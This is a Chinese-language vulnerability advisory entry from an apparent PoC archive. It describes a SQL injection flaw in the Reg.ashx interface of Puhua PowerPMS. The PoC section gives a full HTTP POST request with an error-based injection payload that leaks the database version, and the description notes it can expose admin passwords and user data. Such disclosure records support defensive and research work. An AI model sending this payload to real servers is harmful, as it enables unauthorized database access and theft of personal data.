---
title: 普华科技-PowerPMS Reg.ashx接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 普华科技PowerPMS Reg
published: '2025-10-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10274.html
biupoc_url: https://poc.biu.life/ti/tnedSxHp77VEg5rGW4YZBgOFvZVM_jCnlPJ9sWwY2yIwY1HORIm_IpejT8rMZ1nGbG9Exg2XZ7nJE3RKPBUKMaA3Wh9rkYgfjmnCpLDxR4-bItzu
references:
- https://cn-sec.com/archives/4769656.html
- https://mrxn.net/jswz/powerpms-Reg-sqli.html
- https://cn-sec.com/archives/4587267.html
- https://cn-sec.com/archives/4613249.html
- https://www.ddpoc.com/DVB-2025-10274.html
---

# 普华科技-PowerPMS Reg.ashx接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tnedSxHp77VEg5rGW4YZBgOFvZVM_jCnlPJ9sWwY2yIwY1HORIm_IpejT8rMZ1nGbG9Exg2XZ7nJE3RKPBUKMaA3Wh9rkYgfjmnCpLDxR4-bItzu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：普华科技PowerPMS Reg
- **收录日期**：2025-10-19
- **PoC 状态**：Public

## 描述

普华PowerpmsReg.ashx SQL注入漏洞，攻击者除了可以利用 SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
POST /weixin3.0/Reg.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 23
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

hum=1'and 1<@@VERSION--
```

独立文件：[`pocs/2025/2025_普华科技-powerpms-reg-ashx接口存在sql注入漏洞.http`](../../pocs/2025/2025_普华科技-powerpms-reg-ashx接口存在sql注入漏洞.http)


## 参考链接

- https://cn-sec.com/archives/4769656.html
- https://mrxn.net/jswz/powerpms-Reg-sqli.html
- https://cn-sec.com/archives/4587267.html
- https://cn-sec.com/archives/4613249.html
- https://www.ddpoc.com/DVB-2025-10274.html
